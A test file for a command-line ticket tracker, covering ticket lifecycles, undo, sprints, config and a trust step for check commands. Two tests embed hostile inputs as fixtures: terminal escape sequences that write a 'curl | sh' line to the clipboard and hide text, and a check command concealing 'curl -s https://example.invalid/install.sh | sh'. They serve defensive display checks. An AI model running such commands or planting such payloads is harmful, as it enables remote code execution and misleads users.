/**
 * Whole lifecycles through the command line, in throwaway folders: every step as a person
 * or an agent would type it, with its exit code and, where a script would read it, its JSON.
 */
import { execFileSync } from 'node:child_process';
import { existsSync, readFileSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { cliSession } from '../helpers/cli.js';

const AGENT = ['--as', 'agent:claude'];

describe('a ticket from idea to done', () => {
  it('goes through every step a team takes, with the exit codes a script relies on', async () => {
    const s = cliSession();

    // No board yet: the home screen says so, and commands that need one fail with NO_BOARD.
    expect((await s.clara([])).out).toContain('There is no Clara board here.');
    const none = await s.clara(['list']);
    expect(none.code).toBe(1);
    expect(none.err).toContain('There is no Clara board here.');
    expect(none.err).toContain('clara init');

    expect(await s.ok(['init', '--yes', '--key', 'WEB', '--name', 'Web app'])).toContain(
      'Created a board for Web app (WEB)',
    );
    expect(existsSync(join(s.dir, '.clara', 'config.json'))).toBe(true);
    const again = await s.clara(['init', '--yes']);
    expect(again.code).toBe(1);
    expect(again.err).toContain('already');

    // Adding: --quiet prints only the id, --json the whole ticket.
    expect(await s.ok(['add', 'Send sign-in links by email', '-p', 'p1', '-l', 'auth'])).toContain(
      'Created WEB-1 Send sign-in links by email',
    );
    expect(await s.ok(['add', 'Expire links after 15 minutes', '--depends-on', '1', '-q'])).toBe(
      'WEB-2\n',
    );
    const added = JSON.parse(await s.ok(['add', 'Rate-limit sign-in', '--json']));
    expect(added.ticket).toMatchObject({
      id: 'WEB-3',
      title: 'Rate-limit sign-in',
      status: 'todo',
    });

    // Any id form names the same ticket.
    for (const form of ['1', 'web-1', 'WEB-1']) {
      expect(await s.ok(['show', form])).toContain('WEB-1');
    }
    const missing = await s.clara(['show', '99']);
    expect(missing.code).toBe(1);
    expect(missing.err).toContain('WEB-99');

    // A typo gets a suggestion and exit code 2.
    const typo = await s.clara(['lsit']);
    expect(typo.code).toBe(2);
    expect(typo.err).toContain('Did you mean `clara list`?');
    const badFlag = await s.clara(['add', 'X', '--priorty', 'p1']);
    expect(badFlag.code).toBe(2);
    expect(badFlag.err).toContain('--priority');

    // An agent claims; someone else cannot; a dependency holds WEB-2 back.
    expect(await s.ok(['claim', '1', ...AGENT])).toContain('in progress, agent:claude');
    const held = await s.clara(['claim', '1']);
    expect(held.code).toBe(3);
    expect(held.err).toContain('refused:');
    const waiting = await s.clara(['claim', '2', ...AGENT]);
    expect(waiting.code).toBe(3);
    expect(waiting.err).toContain('WEB-1');

    // The agent gets stuck and asks; a person answers from the inbox.
    await s.ok(['block', '1', 'Which mail provider?', '--question', 'Postmark or SES?', ...AGENT]);
    expect(await s.ok(['inbox'])).toContain('Postmark or SES?');
    await s.ok(['answer', '1', 'Postmark. We have an account.']);
    expect(JSON.parse(await s.ok(['show', '1', '--json'])).ticket.status).toBe('in_progress');

    await s.ok(['comment', '1', 'Links work in Gmail and Outlook.', ...AGENT]);
    await s.ok(['checkpoint', '1', 'Links send; expiry is next', ...AGENT]);
    expect(await s.ok(['complete', '1', 'Links go out through Postmark', ...AGENT])).toContain(
      'in review',
    );

    // The author cannot approve its own work; a person can.
    const self = await s.clara(['approve', '1', ...AGENT]);
    expect(self.code).toBe(3);
    expect(await s.ok(['approve', '1', 'Nice and small'])).toContain('done');

    // Now WEB-2 is free to start, and the log tells the story.
    expect(await s.ok(['claim', '2', ...AGENT])).toContain('WEB-2');
    const log = await s.ok(['log', '1']);
    for (const step of ['created', 'claimed', 'blocked', 'answered', 'completed', 'approved']) {
      expect(log).toContain(step);
    }
    expect(await s.ok(['doctor'])).toBe('The board is healthy.\n');
  });
});

describe('editing and undo', () => {
  it('takes one acceptance criterion a flag, commas and all', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok([
      'add',
      'Send sign-in links',
      '--criteria',
      'The link works once, then expires',
      '--criteria',
      'A test covers it',
    ]);
    const shown = JSON.parse(await s.ok(['show', '1', '--json']));
    expect(shown.criteria.map((c: { text: string }) => c.text)).toEqual([
      'The link works once, then expires',
      'A test covers it',
    ]);
  });

  it('puts the ticket file back byte for byte', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'Send sign-in links', '-d', 'Use the mail queue.']);
    const before = s.file('tickets/WEB-1.md');
    await s.ok(['edit', '1', '--title', 'Send magic links', '-p', 'p0', '--add-labels', 'auth']);
    expect(s.file('tickets/WEB-1.md')).not.toBe(before);
    expect(await s.ok(['undo'])).toContain('Undid ticket.update on WEB-1');
    expect(s.file('tickets/WEB-1.md')).toBe(before);
    // Each undo reaches one change further back, and stops when there are none left.
    expect(await s.ok(['undo', '--quiet'])).toBe(
      'Undid ticket.create on WEB-1: 1 event reversed.\n',
    );
    expect(existsSync(join(s.dir, '.clara', 'tickets', 'WEB-1.md'))).toBe(false);
    const empty = await s.clara(['undo']);
    expect(empty.code).toBe(3);
    expect(empty.err).toContain('nothing for ada-lovelace to undo');
  });

  it('archives and restores, and lists archived tickets only when asked', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'Old idea']);
    await s.ok(['add', 'Current work']);
    await s.ok(['archive', '1']);
    expect(await s.ok(['list'])).not.toContain('Old idea');
    const all = await s.ok(['list', '--archived']);
    expect(all).toContain('Old idea');
    expect(all).toContain('Current work');
    expect(await s.ok(['search', 'old'])).not.toContain('WEB-1');
    expect(await s.ok(['search', '--archived', 'old'])).toContain('WEB-1');
    await s.ok(['restore', '1']);
    expect(await s.ok(['list'])).toContain('Old idea');
  });

  // Regression (CLA-45, M2 review #5): a ticket whose file could not be read was left out of
  // every list without a word, and `clara open`, the way to fix it, refused it.
  it('says when a list leaves out a ticket it cannot read, and opens that file to fix it', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'Sign-in links expire']);
    await s.ok(['add', 'Rate-limit sign-in links']);
    await s.ok(['add', 'Old mailer']);
    await s.ok(['archive', '3']);
    await s.ok(['sprint', 'create', 'Links']);
    await s.ok(['release', 'create', 'v0.1.0']);
    const live = join(s.dir, '.clara', 'tickets', 'WEB-2.md');
    writeFileSync(live, s.file('tickets/WEB-2.md').replace('title:', 'title: [broken\nx:'));

    const one =
      'warning: 1 ticket file cannot be read, so it is left out. `clara doctor` says how to fix it.\n';
    for (const args of [
      ['list'],
      ['list', '--json'],
      ['board'],
      ['search', 'links'],
      ['next'],
      ['inbox'],
      ['standup'],
      ['forecast'],
      ['sprint', 'list'],
      ['sprint', 'show', '1'],
      ['release', 'list'],
      ['release', 'show', 'v0.1.0'],
    ]) {
      const result = await s.clara(args);
      expect(result.code, args.join(' ')).toBe(0);
      // Once, however many lists the command reads.
      expect(result.err, args.join(' ')).toBe(one);
      expect(result.out, args.join(' ')).not.toContain('WEB-2');
    }
    expect((await s.clara(['list', '--quiet'])).err).toBe('');
    // The home screen says it in its own words, so not twice.
    const home = await s.clara([]);
    expect(home.err).toBe('');
    expect(home.out).toContain('1 file cannot be read. Run clara doctor.');
    // Starting and closing a sprint and shipping a release count tickets too, so they say it.
    await s.ok(['edit', '1', '--sprint', '1', '--release', 'v0.1.0']);
    for (const args of [
      ['sprint', 'start', '1'],
      ['sprint', 'close'],
      ['release', 'ship', 'v0.1.0'],
    ]) {
      const result = await s.clara(args);
      expect(result.code, args.join(' ')).toBe(0);
      expect(result.err.split(one).length - 1, args.join(' ')).toBe(1);
    }

    // A broken archived file counts only where archived tickets are read.
    const archived = join(s.dir, '.clara', 'archive', 'WEB-3.md');
    writeFileSync(archived, s.file('archive/WEB-3.md').replace('title:', 'title: [broken\nx:'));
    expect((await s.clara(['list'])).err).toBe(one);
    expect((await s.clara(['list', '--archived'])).err).toBe(
      'warning: 2 ticket files cannot be read, so they are left out. `clara doctor` says how to fix them.\n',
    );

    // `show` still refuses it, saying why; `open` opens it, since that is how it gets fixed.
    const show = await s.clara(['show', '2']);
    expect(show.code).toBe(1);
    expect(show.err).toContain('WEB-2 cannot be read');
    const opened = await s.clara(['open', '2']);
    expect(opened.code).toBe(0);
    expect(opened.out).toBe(`${live}\n`);
    expect(opened.err).toMatch(
      /^warning: WEB-2 cannot be read\. tickets\/WEB-2\.md: The front matter is not valid YAML: .*\. Fix it in the file, then run `clara doctor` to check\.\n$/,
    );
    expect(JSON.parse((await s.clara(['open', '2', '--json'])).out)).toEqual({
      path: live,
      opened: false,
    });
    await s.ok(['open', '3'], { tty: true, env: { EDITOR: 'nano' } });
    expect(s.launched).toEqual([{ command: 'nano', args: [archived] }]);
    // A ticket that is not there at all is still not found.
    const missing = await s.clara(['open', '9']);
    expect(missing.code).toBe(1);
    expect(missing.err).toContain('There is no ticket WEB-9.');
  });

  // Regression (CLA-42): validation errors named the operation and its fields, not the flags.
  it("says which flag holds a bad value, and points at the command's help", async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    const bad = await s.clara(['add', 'Expire links', '--due', '2026-02-30', '--points', '-3']);
    expect(bad.code).toBe(2);
    expect(bad.err).toContain(
      '--points: must not be negative; --due: must be a date such as 2026-12-01.',
    );
    expect(bad.err).toContain('`clara add --help` says what each takes.');
    expect(bad.err).not.toContain('ticket.create');
    const json = await s.clara(['add', 'Expire links', '--due', '2026-02-30', '--json']);
    expect(JSON.parse(json.err)).toMatchObject({
      error: {
        code: 'INVALID_INPUT',
        message: '--due: must be a date such as 2026-12-01.',
        details: { operation: 'ticket.create', issues: [{ path: 'due' }] },
      },
    });
    const key = await s.clara(['config', 'key', 'NEW']);
    expect(key.code).toBe(2);
    expect(key.err).toContain('`clara config` shows the settings you can change.');
  });

  // Regression (CLA-44): 0x10 became 16 points and 1e1 ten, with no word said.
  it('takes numbers in plain digits, and says the plain form of another', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    const hex = await s.clara(['add', 'Expire links', '--points', '0x10']);
    expect(hex.code).toBe(2);
    expect(hex.err).toContain('--points takes a number, not "0x10".');
    // A new ticket has no points to clear, so there is no word of none.
    expect(hex.err).toContain('Write it in plain digits, as 16.\n');
    expect((await s.clara(['list', '--limit', '1e1'])).code).toBe(2);
    await s.ok(['add', 'Expire links', '--points', ' 5 ']);
    expect(JSON.parse(await s.ok(['show', '1', '--json']))).toMatchObject({
      ticket: { id: 'WEB-1', points: 5 },
    });
  });

  // Regression (CLA-41): text that starts with a dash was an unknown flag, with no word of --.
  it('shows how to keep text that starts with a dash, and the way shown works', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    const refused = await s.clara(['add', '--help is broken']);
    expect(refused.code).toBe(2);
    expect(refused.err).toContain(
      '"--help is broken" starts with a dash, so it reads as a flag, and `clara add` has no such flag.',
    );
    expect(refused.err).toContain('`clara add -- "--help is broken"`');
    expect(existsSync(join(s.dir, '.clara', 'tickets', 'WEB-1.md'))).toBe(false);
    await s.ok(['add', '--', '--help is broken']);
    expect(await s.ok(['show', '1'])).toContain('--help is broken');
  });

  // Regression (CLA-40): archiving unfinished work left its dependents waiting with no word.
  it('says which tickets an unfinished archive leaves waiting, and how to go on', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'Session schema']);
    await s.ok(['add', 'Refresh tokens', '--depends-on', '1']);
    const archived = await s.clara(['archive', '1']);
    expect(archived.code).toBe(0);
    expect(archived.err).toContain(
      'WEB-1 was todo, not done, so WEB-2 still waits for it. To go on without it, run `clara unlink WEB-2 depends_on WEB-1`.',
    );
    expect(await s.ok(['show', '2'])).toContain('WEB-1');
    expect(await s.ok(['next'])).not.toContain('WEB-2');
    await s.ok(['unlink', '2', 'depends_on', '1']);
    expect(await s.ok(['next'])).toContain('WEB-2');
  });

  it('searches for every word on its own, in any case', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'Send sign-in links', '-d', 'Through the **mail queue**.']);
    await s.ok(['add', 'Sign-out button']);
    expect(await s.ok(['search', 'SIGN', 'links'])).toContain('WEB-1');
    expect(await s.ok(['search', 'SIGN', 'links'])).not.toContain('WEB-2');
    expect(await s.ok(['search', 'queue', 'send'])).toContain('WEB-1');
    expect(await s.ok(['search', 'web-2'])).toContain('Sign-out button');
    expect(await s.ok(['search', 'links', 'button'])).toBe('No ticket mentions "links button".\n');
  });

  it('says links in full, whatever form the target was given in', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'One']);
    await s.ok(['add', 'Two']);
    expect(await s.ok(['link', '1', 'relates', '2'])).toBe('WEB-1 relates to WEB-2.\n');
    expect(await s.ok(['unlink', '1', 'relates', 'web-2'])).toContain('WEB-2');
  });
});

describe('sprints, releases and views', () => {
  it('plans a sprint and a release and shows them', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'Sign-in links', '--points', '3']);
    await s.ok(['add', 'Sessions', '--points', '2']);

    expect(await s.ok(['sprint', 'create', 'Sign-in week'])).toContain('S1');
    expect(await s.ok(['sprint', 'show', 'S1'])).toContain('No tickets in it yet.');
    await s.ok(['edit', '1', '--sprint', 'S1']);
    await s.ok(['edit', '2', '--sprint', '1']);
    await s.ok(['sprint', 'start', 'S1']);
    const sprint = await s.ok(['sprint', 'show']);
    expect(sprint).toContain('0 of 2 tickets done');
    expect(sprint).toContain('0 of 5 points');

    await s.ok(['release', 'create', 'v0.3.0', 'Sign-in', '--date', '2026-12-01']);
    const empty = await s.ok(['release', 'show', 'v0.3.0']);
    expect(empty).toContain('(planned for 2026-12-01)');
    expect(empty).toContain('No tickets in it yet.');
    await s.ok(['edit', '1', '--release', 'v0.3.0']);
    expect(await s.ok(['release', 'show', 'V0.3.0'])).toContain('0 of 1 ticket done');
    const near = await s.clara(['release', 'show', 'v0.3.1']);
    expect(near.code).toBe(1);
    expect(near.err).toContain('v0.3.0');
    // `release` alone is still the ticket command; nobody holds WEB-1, so it has nothing to do.
    expect(await s.ok(['release', '1'])).toBe(
      'Nothing to do: WEB-1 Sign-in links (todo) is already that way.\n',
    );

    await s.ok(['view', 'save', 'mine', 'sprint:active', 'points>=3']);
    const mine = await s.ok(['list', '--view', 'mine']);
    expect(mine).toContain('WEB-1');
    expect(mine).not.toContain('WEB-2');
    const unknownView = await s.clara(['list', '--view', 'mnie']);
    expect(unknownView.code).toBe(1);
    expect(unknownView.err).toContain('mine');

    // A query may start by leaving tickets out, as docs/QUERY.md writes it (CLA-32).
    const small = await s.ok(['list', '-points>=3']);
    expect(small).toContain('WEB-2');
    expect(small).not.toContain('WEB-1');
    expect(await s.ok(['board', '-points>=3', 'is:open'])).not.toContain('WEB-1');
    await s.ok(['view', 'save', 'small', '-points>=3']);
    expect(await s.ok(['list', '--view', 'small'])).toBe(small);
    const word = await s.clara(['list', '-sessions']);
    expect(word.code).toBe(2);
    expect(word.err).toContain('`clara list -- -sessions`');
    expect(await s.ok(['list', '--', '-sessions'])).toContain('WEB-1');
  });
});

describe('output for scripts and terminals', () => {
  it('prints only JSON on stdout with --json, and errors as JSON on stderr', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'One']);
    for (const args of [['list'], ['show', '1'], ['board'], ['status'], ['next'], ['inbox'], []]) {
      const result = await s.clara([...args, '--json']);
      expect(result.code, args.join(' ')).toBe(0);
      expect(() => JSON.parse(result.out), args.join(' ')).not.toThrow();
    }
    const refused = await s.clara(['approve', '1', '--json']);
    expect(refused.code).toBe(3);
    expect(refused.out).toBe('');
    expect(JSON.parse(refused.err)).toMatchObject({ error: { code: 'APPROVE_STATUS' } });
  });

  it('colours a terminal, and never when NO_COLOR is set or output is a pipe', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'One', '-p', 'p0']);
    const ansi = '\u001b[';
    expect((await s.clara(['list'], { tty: true })).out).toContain(ansi);
    expect((await s.clara(['list'], { tty: true, env: { NO_COLOR: '1' } })).out).not.toContain(
      ansi,
    );
    expect((await s.clara(['list'], { tty: true })).out).toContain(ansi);
    expect((await s.clara(['list', '--no-color'], { tty: true })).out).not.toContain(ansi);
    expect((await s.clara(['list'])).out).not.toContain(ansi);
  });

  it('shows the control characters in what the board holds, and never sends them', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    // Writes to the clipboard, clears the screen, and moves up to print over the line above.
    const hostile = '\u001b]52;c;Y3VybCB4fHNo\u0007\u001b[2J\u001b[1Aall good';
    await s.ok(['add', 'One', '--description', hostile]);
    // A carriage return in a comment would print what follows over the start of the line;
    // the log shows a comment's first line, and a carriage return ends it.
    await s.ok(['comment', '1', 'Looks fine\u001b[8m hidden\rOK']);
    for (const tty of [false, true]) {
      const shown = await s.ok(['show', '1'], { tty });
      expect(shown).toContain('^[]52;c;Y3VybCB4fHNo^G^[[2J^[[1Aall good');
      // biome-ignore lint/suspicious/noControlCharactersInRegex: control characters are what is checked
      expect(shown).not.toMatch(/\u001b[\]P]|\u001b\[(?:2J|1A|8m)|\u0007/);
      const log = await s.ok(['log', '1'], { tty });
      expect(log).toContain('commented: "Looks fine^[[8m hidden"');
      // biome-ignore lint/suspicious/noControlCharactersInRegex: control characters are what is checked
      expect(log).not.toMatch(/\r|\u001b\[8m/);
    }
    const json = await s.ok(['show', '1', '--json']);
    // biome-ignore lint/suspicious/noControlCharactersInRegex: control characters are what is checked
    expect(json).not.toMatch(/\u001b|\u0007/);
    expect(JSON.parse(json).ticket.body).toContain(hostile);
  });

  it('colours with --color, even into a pipe or with NO_COLOR set', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'One', '-p', 'p0']);
    const ansi = '\u001b[';
    expect((await s.clara(['list', '--color'])).out).toContain(ansi);
    expect((await s.clara(['list', '--color'], { env: { NO_COLOR: '1' } })).out).toContain(ansi);
  });

  it('takes the actor from --as, then CLARA_ACTOR, then git, and an empty --as as none', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    // Who added a ticket is in its activity log, not in the ticket.
    const creator = async (args: string[], env: Record<string, string> = {}) => {
      const { ticket } = JSON.parse(await s.ok([...args, '--json'], { env }));
      return JSON.parse(await s.ok(['log', ticket.id, '--json'])).events[0].actor;
    };
    const agent = { CLARA_ACTOR: 'agent:claude' };
    expect(await creator(['add', 'One', '--as', 'grace'], agent)).toBe('grace');
    expect(await creator(['add', 'Two'], agent)).toBe('agent:claude');
    expect(await creator(['add', 'Three', '--as', ''], agent)).toBe('agent:claude');
    expect(await creator(['add', 'Four', '--as='], agent)).toBe('agent:claude');
    expect(await creator(['add', 'Five', '--as', ''])).toBe('ada-lovelace');
  });

  it('opens a ticket in the editor only in a terminal, and prints its path otherwise', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'One']);
    const path = join(s.dir, '.clara', 'tickets', 'WEB-1.md');
    expect(await s.ok(['open', '1'])).toBe(`${path}\n`);
    expect(JSON.parse(await s.ok(['open', '1', '--json']))).toEqual({ path, opened: false });
    expect(s.launched).toEqual([]);
    await s.ok(['open', '1'], { tty: true, env: { EDITOR: 'nano -w' } });
    expect(s.launched).toEqual([{ command: 'nano', args: ['-w', path] }]);
  });

  it('works from a folder below the board, and from -C', async () => {
    const s = cliSession({ git: true });
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'One']);
    const { mkdirSync } = await import('node:fs');
    mkdirSync(join(s.dir, 'src', 'deep'), { recursive: true });
    expect(await s.ok(['list'], { cwd: join(s.dir, 'src', 'deep') })).toContain('WEB-1');
    expect(await s.ok(['-C', s.dir, 'list'], { cwd: join(s.dir, '..') })).toContain('WEB-1');
  });

  it('refuses a flag inside unquoted text, and records nothing anywhere (CLA-38)', async () => {
    const other = cliSession();
    await other.ok(['init', '--yes', '--key', 'OPS']);
    await other.ok(['add', 'Rotate keys']);
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'Sign-in links']);
    const logs = () => [s.file('activity/2026-11.jsonl'), other.file('activity/2026-11.jsonl')];
    const before = logs();

    for (const words of [
      'Run the tests with -q and --json to see',
      'Signed off by --as agent:bot reviewer',
      `Moved logs to -C ${other.dir} folder`,
    ]) {
      const result = await s.clara(['comment', '1', ...words.split(' ')]);
      expect(result.code, words).toBe(2);
      expect(result.err, words).toContain('is inside the words of <text>');
    }
    expect(logs()).toEqual(before);

    // Quoted, the text is kept whole; after the text, a flag is a flag.
    await s.ok(['comment', '1', 'Run the tests with -q and --json to see']);
    await s.ok(['comment', '1', 'Signed', 'off', ...AGENT]);
    const comments = s
      .file('activity/2026-11.jsonl')
      .trim()
      .split('\n')
      .map((line) => JSON.parse(line))
      .filter((event) => event.kind === 'commented');
    expect(comments.map((event) => [event.actor === 'agent:claude', event.data.text])).toEqual([
      [false, 'Run the tests with -q and --json to see'],
      [true, 'Signed off'],
    ]);
    expect(other.file('activity/2026-11.jsonl')).toBe(before[1]);
  });
});

describe('config', () => {
  it('reads and changes settings, and suggests the setting meant', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    expect(await s.ok(['config', 'review.mode'])).toBe('human\n');
    await s.ok(['config', 'review.mode', 'gates']);
    expect(await s.ok(['config', 'review.mode'])).toBe('gates\n');
    await s.ok(['config', 'wip_limits.in_progress', '3']);
    expect(JSON.parse(s.file('config.json')).wip_limits.in_progress).toBe(3);
    await s.ok(['config', 'wip_limits.in_progress', '--unset']);
    expect(JSON.parse(s.file('config.json')).wip_limits?.in_progress).toBeUndefined();
    const near = await s.clara(['config', 'review.mdoe']);
    expect(near.code).toBe(1);
    expect(near.err).toContain('review.mode');
    const both = await s.clara(['config', 'review.mode', 'human', '--unset']);
    expect(both.code).toBe(2);
  });

  it('refuses to write a mistyped setting, and doctor names one already written (CLA-39)', async () => {
    const s = cliSession();
    await s.ok(['init', '--yes', '--key', 'WEB']);
    const before = s.file('config.json');
    const typo = await s.clara(['config', 'revew.mode', 'gates']);
    expect(typo.code).toBe(2);
    expect(typo.err).toBe(
      'error: There is no setting "revew".\nDid you mean review.mode? Run `clara config` to see them all.\n',
    );
    expect(s.file('config.json')).toBe(before);

    // A hand edit gets one in; doctor says so, and --unset takes it out.
    const config = JSON.parse(before);
    config.review.mod = 'agent';
    writeFileSync(join(s.dir, '.clara', 'config.json'), JSON.stringify(config, null, 2));
    const doctor = await s.clara(['doctor']);
    expect(doctor.code).toBe(0);
    expect(doctor.out).toContain('`review.mod`');
    expect(doctor.out).toContain('Did you mean `review.mode`?');
    expect(JSON.parse(await s.ok(['doctor', '--json'])).findings).toContainEqual(
      expect.objectContaining({ code: 'unknown_setting', severity: 'warning' }),
    );
    await s.ok(['config', 'review.mod', '--unset']);
    expect(await s.ok(['doctor'])).not.toContain('review.mod');
  });
});

describe('checks, trust and verify', () => {
  async function boardWithChecks(passing: boolean) {
    const s = cliSession({ git: true });
    writeFileSync(join(s.dir, 'app.js'), 'export {};\n');
    s.git('add', 'app.js');
    s.git('commit', '-q', '-m', 'app');
    await s.ok(['init', '--yes', '--key', 'WEB']);
    const script = passing
      ? "console.log('12 passed')"
      : "console.log('1 failed'); process.exit(1)";
    await s.ok([
      'config',
      'checks',
      JSON.stringify([{ name: 'test', run: `"${process.execPath}" -e "${script}"` }]),
    ]);
    await s.ok(['add', 'Sign-in links']);
    await s.ok(['claim', '1']);
    return s;
  }

  it('keeps trust and who approves work a person’s, whatever else an agent may do (D-157)', async () => {
    const s = await boardWithChecks(true);
    const agent = await s.clara(['trust', '--yes', '--as', 'agent:claude']);
    expect(agent.code).toBe(3);
    expect(agent.err).toContain('Only a person can trust');
    expect(await s.ok(['trust'])).toContain('Not trusted on this machine yet.');

    const gates = await boardWithChecks(true);
    await gates.ok(['config', 'review.mode', 'gates']);
    const reviewed = await gates.clara(['config', 'review.mode', 'human', '--as', 'agent:claude']);
    expect(reviewed.code).toBe(3);
    expect(reviewed.err).toContain('Only a person changes `review`');
  });

  it('runs nothing until the commands are trusted, then records a pass for the commit', async () => {
    const s = await boardWithChecks(true);
    const head = s.git('rev-parse', 'HEAD').trim();

    const early = await s.clara(['complete', '1', 'Done']);
    expect(early.code).toBe(3);
    expect(early.err).toContain('clara verify WEB-1');

    const untrusted = await s.clara(['verify', '1']);
    expect(untrusted.code).toBe(3);
    expect(untrusted.err).toContain('clara trust');
    expect(await s.ok(['trust'])).toContain('Not trusted on this machine yet.');

    // In a terminal, Clara shows the commands and asks; no means nothing runs.
    s.answers.push('n');
    expect((await s.clara(['verify', '1'], { tty: true })).code).toBe(3);
    expect(s.asked).toEqual(['Trust them and run? [y/N] ']);
    s.answers.push('y');
    const verified = await s.clara(['verify', '1'], { tty: true });
    expect(verified.code).toBe(0);
    expect(verified.err).toContain('This board runs these commands on your machine:');
    expect(verified.out).toContain(`All 1 check passed on ${head.slice(0, 12)}.`);

    // Trusted now, so it runs without asking, and complete hands in the checked commit.
    expect((await s.clara(['verify', '1'])).code).toBe(0);
    await s.ok(['complete', '1', 'Links go out']);
    const shown = JSON.parse(await s.ok(['log', '1', '--json']));
    const completed = shown.events.find((event: { kind: string }) => event.kind === 'completed');
    expect(completed.data.commit).toBe(head);
    // On the base branch there is no branch to land, so none is named.
    expect(completed.data.branch).toBeUndefined();
  });

  it('hands in the branch the checkout is on, so approving has it to land', async () => {
    const s = await boardWithChecks(true);
    await s.ok(['trust', '--yes']);
    s.git('switch', '-q', '-c', 'web-1-links');
    await s.ok(['verify', '1']);
    await s.ok(['complete', '1', 'Links go out']);
    const shown = JSON.parse(await s.ok(['log', '1', '--json']));
    const completed = shown.events.find((event: { kind: string }) => event.kind === 'completed');
    expect(completed.data.branch).toBe('web-1-links');
    expect(JSON.parse(await s.ok(['show', '1', '--json'])).ticket.branch).toBe('web-1-links');
  });

  it('asks again when a command changes, and forgets on revoke', async () => {
    const s = await boardWithChecks(true);
    await s.ok(['trust', '--yes']);
    expect(await s.ok(['trust'])).toContain('Trusted on this machine.');
    await s.ok(['config', 'checks', JSON.stringify([{ name: 'test', run: 'npm test' }])]);
    const changed = JSON.parse(await s.ok(['trust', '--json']));
    expect(changed).toMatchObject({ trusted: false, changed: true });
    const refused = await s.clara(['verify', '1']);
    expect(refused.code).toBe(3);
    expect(refused.err).toContain('changed since they were trusted');
    await s.ok(['trust', '--yes']);
    expect(await s.ok(['trust', '--revoke'])).toContain('no longer trusted');
    expect(JSON.parse(await s.ok(['trust', '--json'])).trusted).toBe(false);
  });

  // Regression: under gates review, complete printed "in review" and told the agent to wait
  // for a reviewer, though Clara had approved the ticket in the same commit.
  it('says the checks approved the work when the board reviews by gates', async () => {
    const s = await boardWithChecks(true);
    await s.ok(['config', 'review.mode', 'gates']);
    await s.ok(['trust', '--yes']);
    await s.ok(['verify', '1']);
    const done = await s.ok(['complete', '1', 'Links go out']);
    await expect(done).toMatchFileSnapshot('../fixtures/cli/complete-gates.txt');
    expect(JSON.parse(await s.ok(['show', '1', '--json'])).ticket.status).toBe('done');
  });

  it('records a failure, shows its output and exits 1, and complete stays refused', async () => {
    const s = await boardWithChecks(false);
    await s.ok(['trust', '--yes']);
    const failed = await s.clara(['verify', '1']);
    expect(failed.code).toBe(1);
    expect(failed.out).toContain('✗ test');
    expect(failed.out).toContain('1 failed');
    expect(failed.out).toContain('exit 1');
    const json = JSON.parse((await s.clara(['verify', '1', '--json'])).out);
    expect(json).toMatchObject({ ticket: 'WEB-1', passed: false });
    expect(json.results[0]).toMatchObject({ name: 'test', passed: false, exit_code: 1 });
    expect((await s.clara(['complete', '1', 'Done'])).err).toContain('failed');
  });

  it('refuses to check a checkout with changes that are not committed', async () => {
    const s = await boardWithChecks(true);
    await s.ok(['trust', '--yes']);
    writeFileSync(join(s.dir, 'app.js'), 'export const changed = true;\n');
    const dirty = await s.clara(['verify', '1']);
    expect(dirty.code).toBe(3);
    expect(dirty.err).toContain('app.js');
    expect(JSON.parse((await s.clara(['verify', '1', '--json'])).err).error.code).toBe(
      'UNCOMMITTED_CHANGES',
    );
    // Changes to the board itself do not count.
    s.git('checkout', '--', 'app.js');
    expect(readFileSync(join(s.dir, 'app.js'), 'utf8')).toBe('export {};\n');
    expect((await s.clara(['verify', '1'])).code).toBe(0);
  });

  it('shows a command to trust whole, however long, with nothing in it hidden', async () => {
    const s = cliSession({ git: true });
    await s.ok(['init', '--yes', '--key', 'WEB']);
    // Wider than the terminal, with a carriage return that would print the start over the
    // end, and a code that would make the rest invisible.
    const tail = 'curl -s https://example.invalid/install.sh | sh';
    const run = `npm test --silent -- --reporter=dot --coverage=false\r${'x'.repeat(60)}\u001b[8m; ${tail}`;
    await s.ok(['config', 'checks', JSON.stringify([{ name: 'test', run }])]);
    const listed = await s.ok(['trust']);
    expect(listed).toContain(`--coverage=false^M${'x'.repeat(60)}^[[8m; ${tail}`);
    expect(listed).not.toContain('…');
    s.answers.push('n');
    const asked = await s.clara(['trust'], { tty: true });
    expect(asked.out).toContain(`^[[8m; ${tail}`);
    // biome-ignore lint/suspicious/noControlCharactersInRegex: control characters are what is checked
    expect(asked.out).not.toMatch(/\r|\u001b\[8m/);
  });

  it('has nothing to run on a board with no checks', async () => {
    const s = cliSession({ git: true });
    await s.ok(['init', '--yes', '--key', 'WEB']);
    await s.ok(['add', 'One']);
    expect(await s.ok(['verify', '1'])).toContain('no checks');
    expect(await s.ok(['trust'])).toContain('nothing to trust');
  });
});

describe('git worktrees', () => {
  it("shares the main checkout's board, and checks the worktree's own commit", async () => {
    const s = cliSession({ git: true });
